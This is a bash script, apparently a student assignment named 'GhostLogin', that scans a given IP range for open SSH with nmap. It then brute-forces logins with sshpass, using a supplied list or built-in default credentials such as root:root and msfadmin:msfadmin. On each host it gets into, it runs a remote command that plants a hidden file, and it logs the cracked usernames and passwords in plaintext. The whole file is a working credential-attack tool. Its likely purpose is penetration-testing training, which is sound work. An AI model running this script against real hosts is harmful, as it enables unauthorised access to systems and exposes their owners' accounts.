#!/bin/bash


#Name: Omri Sharvit, Student Code:s2, Class code: TMagen77347, Lecturer: Eliran Berkovich


#Record start time in epoch seconds
start_time=$(date +%s)

# Checking if the user is root "admin privileges"
user_uid=$(id -u)
if [[ $user_uid = "0" ]]; 
		then
			echo "Root privileges confirmed."
		else
			echo "The script must run with the root account, please try again" | tee -a "./error.log" 2>/dev/null
    exit 1
fi

# Creating an audit folder and audit log files with timestamps
script_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
mkdir -p "${script_dir}/audit"
#Creating timestamped audit log files, general audit file(AF), scanning audit file(SAF), error audit file(EF)
ts=$(date +'%d-%m-%Y_%H-%M-%S')
AF="./audit/${ts}.audit_file.txt"
SAF="./audit/${ts}.scan_audit_file.txt"
EF="./audit/${ts}.error_audit_file.txt"
touch "$AF" "$SAF" "$EF"

echo "Root privileges confirmed." | tee -a "$AF"
echo "Audit files created: $AF, $SAF, $EF" | tee -a "$AF"

# Checking if the user has the required tools installed
echo "Checking if the user has the necessary tools for this script..." | tee -a "$AF"

#Check and install if nmap is missing
function nmap_check(){
    command -v nmap &> /dev/null 
    if [[ $? = "0" ]]; 
		then
			echo "nmap is installed" | tee -a "$AF"
		else
			echo "nmap is not installed. Installing nmap, please wait..." | tee -a "$AF"
			apt update ; apt install nmap -y &> /dev/null
			echo "nmap has been installed" | tee -a "$AF"
    fi        
}

#Check and install if sshpass is missing
function sshpass_check(){
    sshpass_path=$(which sshpass)
    if [[ -z $sshpass_path ]]; 
		then
			echo "sshpass is not installed. Installing sshpass, please wait..." | tee -a "$AF"
			apt update && apt install sshpass -y &> /dev/null
			echo "sshpass has been installed" | tee -a "$AF"
		else
			echo "sshpass is installed" | tee -a "$AF"
    fi 
}

#Check and install if figlet is missing
function figlet_check(){
    command -v figlet &> /dev/null 
    if [[ $? = "0" ]]; 
		then
			echo "figlet is installed" | tee -a "$AF"
		else
			echo "figlet is not installed. Installing figlet, please wait..." | tee -a "$AF"
			apt update ; apt install figlet -y &> /dev/null
			echo "figlet has been installed" | tee -a "$AF"
    fi        
}

nmap_check
sshpass_check
figlet_check

# Welcome Message with Blue & White Colors
echo -e "\e[1;37m" 
figlet "Welcome to"
echo -e "\e[1;34m" 
figlet "GhostLogin"
echo -e "\e[1;37m" 
figlet "Scanning Tool"
echo -e "\e[0m"   

# Requesting a target from the user and validating it.
function task1(){
    echo "Please enter a single IP to target or an IP range or a subnet to scan:" | tee -a "$AF"
    read target
    echo "User entered target: $target" | tee -a "$AF"

#Check validation for standart IPv4, IPv4 ranges and subnets.
    if [[ $target =~ ^(((25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)(/[0-9]{1,2}|-[0-9]{1,3})?)$ ]]; 
		then
			echo "Your input is valid" | tee -a "$AF"
		else
			echo "Your input is incorrect, please try again" | tee -a "$EF"
        exit 1
    fi
}

# ACTIVATING TASK 1
task1

# Scanning the targets if their SSH Services are open
# And then listing the IPs of those targets that have the Service open
function task2(){
    echo "Scanning the target/s ($target) for open SSH services..." | tee -a "$AF"
#Scanning port 22 with nmap to find the accessable targets 
    open_ssh=$(nmap -Pn -n -p22 $target --open -oG - | grep ssh | awk '{print $2}') 
    if [[ -n $open_ssh ]]; 
		then
			echo "The targets that have an open SSH service are:" | tee -a "$SAF"
			echo "$open_ssh" | tee -a "$SAF"
		else
			echo "No targets have been found with open SSH services on $target" | tee -a "$EF"
        exit 1
    fi
}

# ACTIVATING TASK 2
task2

# Provided a credentials file from user then bruteforcing using sshpass 
# If not provided will use a built in credentials file to brute force.
function task3(){
    read -p "Would you like to provide a credentials file for the brute force? [Y/N] " task3answer
    echo "User brute-force choice: $task3answer" | tee -a "$AF"

#Requesting from the user a custom credentials file or a default credentials file will be used
    if [[ ${task3answer,,} == "y" ]]; 
		then
			read -p "Please enter a file path for the credentials file: " cred_userfile
			echo "User provided credentials file: $cred_userfile" | tee -a "$AF"
        if [[ ! -f $cred_userfile ]];
			then
				echo "Error: $cred_userfile does not exist, please try again" | tee -a "$EF"
				task3
            return
        fi
        target_creds_file="$cred_userfile"
    elif [[ ${task3answer,,} == "n" ]]; 
		then
			echo "Proceeding with built-in default credentials..." | tee -a "$AF"
			target_creds_file="/tmp/builtin_creds.txt"
			cat << 'EOF' > "$target_creds_file"
root:root
root:123456
admin:admin
kali:kali
user:password
msfadmin:msfadmin
EOF
		else
			echo "You provided an invalid answer, please try again" | tee -a "$EF"
			task3
        return          
    fi  

    echo "Starting the sshpass brute force..." | tee -a "$AF"
    successful_logins=()
#Through the discovered targets with ips starting brute force with the credentials file
    for ip in $open_ssh; 
		do
			echo "Brute forcing with credentials against $ip..." | tee -a "$AF"
			for string in $(cat "$target_creds_file"); 
				do
				username=$(echo "$string" | cut -d':' -f1)
				password=$(echo "$string" | cut -d':' -f2)

				sshpass -p "$password" ssh -o StrictHostKeyChecking=no \
                                     -o UserKnownHostsFile=/dev/null \
                                     -o ConnectTimeout=3 \
                                     -o PreferredAuthentications=password \
                                     -o PubkeyAuthentication=no \
                                     "$username@$ip" "exit" &> /dev/null

            if [[ $? -eq 0 ]]; 
				then
					echo "Brute force succeeded! Credentials for $ip are:" | tee -a "$SAF"
					echo "$username:$password" | tee -a "$SAF"
					successful_logins+=("$ip:$username:$password")
                break
            fi
        done    
    done    

    if [[ ${#successful_logins[@]} -eq 0 ]]; 
		then 
			echo "No valid credentials were found for any of the targets" | tee -a "$EF"
        exit 1
    fi
}

# ACTIVATING TASK 3 
task3

# The Post Exploitation stage: connecting to the target
# and creating a hidden file on the remote machine.
function task4(){
    for valid_target in "${successful_logins[@]}"; 
		do
			ip=$(echo "$valid_target" | cut -d':' -f1)
			username=$(echo "$valid_target" | cut -d':' -f2)
			password=$(echo "$valid_target" | cut -d':' -f3)

			echo "Connecting with SSH to the target $ip..." | tee -a "$AF"
			echo "Target is $ip, username is: $username, password is $password" | tee -a "$AF"
#Creating a remote hidden file at the target
			sshpass -p "$password" ssh -o StrictHostKeyChecking=no \
                                 -o UserKnownHostsFile=/dev/null \
                                 -o PreferredAuthentications=password \
                                 -o PubkeyAuthentication=no \
                                 "$username@$ip" "touch .ghostlogin.file" 2>/dev/null

			if [[ $? -eq 0 ]]; 
				then
					echo "Post Exploitation succeeded on $ip, a hidden file (.ghostlogin.file) has been created at the target" | tee -a "$SAF"
				else
					echo "Post Exploitation has failed on $ip" | tee -a "$EF"
			fi
    done
}

# ACTIVATING TASK 4
task4

#Output and Reporting showing what targets were successfully accessed
function task5(){
    echo "The targets that were successfully accessed are:" | tee -a "$SAF"
    for succ_tar in "${successful_logins[@]}"; 
		do
			ip=$(echo "$succ_tar" | cut -d':' -f1)
			username=$(echo "$succ_tar" | cut -d':' -f2)
			password=$(echo "$succ_tar" | cut -d':' -f3)
			
			echo "Target: $ip | Username: $username | Password: $password" | tee -a "$SAF"
			
			if [[ "$username" == "root" ]]; 
				then
					echo "The created file command was executed at /root/.ghostlogin.file" | tee -a "$SAF"
				else
					echo "The created file command was executed at /home/$username/.ghostlogin.file" | tee -a "$SAF"
        fi
    done
#Task 6 (Creativity): Statistics , Timestamp, Total Script time.
#Logs script start and end time, calculate duration and add timestamped summary to $SAF
    end_time=$(date +%s)
    script_time=$((end_time - start_time))
    total_accessed=${#successful_logins[@]}
    current_date=$(date +'%Y-%m-%d %H:%M:%S')

    echo "--------------------------------------------------" | tee -a "$SAF"
    echo "Scan Statistics & Execution Info:" | tee -a "$SAF"
    echo "  - Report Timestamp          : $current_date" | tee -a "$SAF"
    echo "  - Total Successful Accesses : $total_accessed" | tee -a "$SAF"
    echo "  - Total Execution Time      : ${script_time} seconds" | tee -a "$SAF"
    echo "==================================================" | tee -a "$SAF"
    
}

#ACTIVATING TASK 5
task5
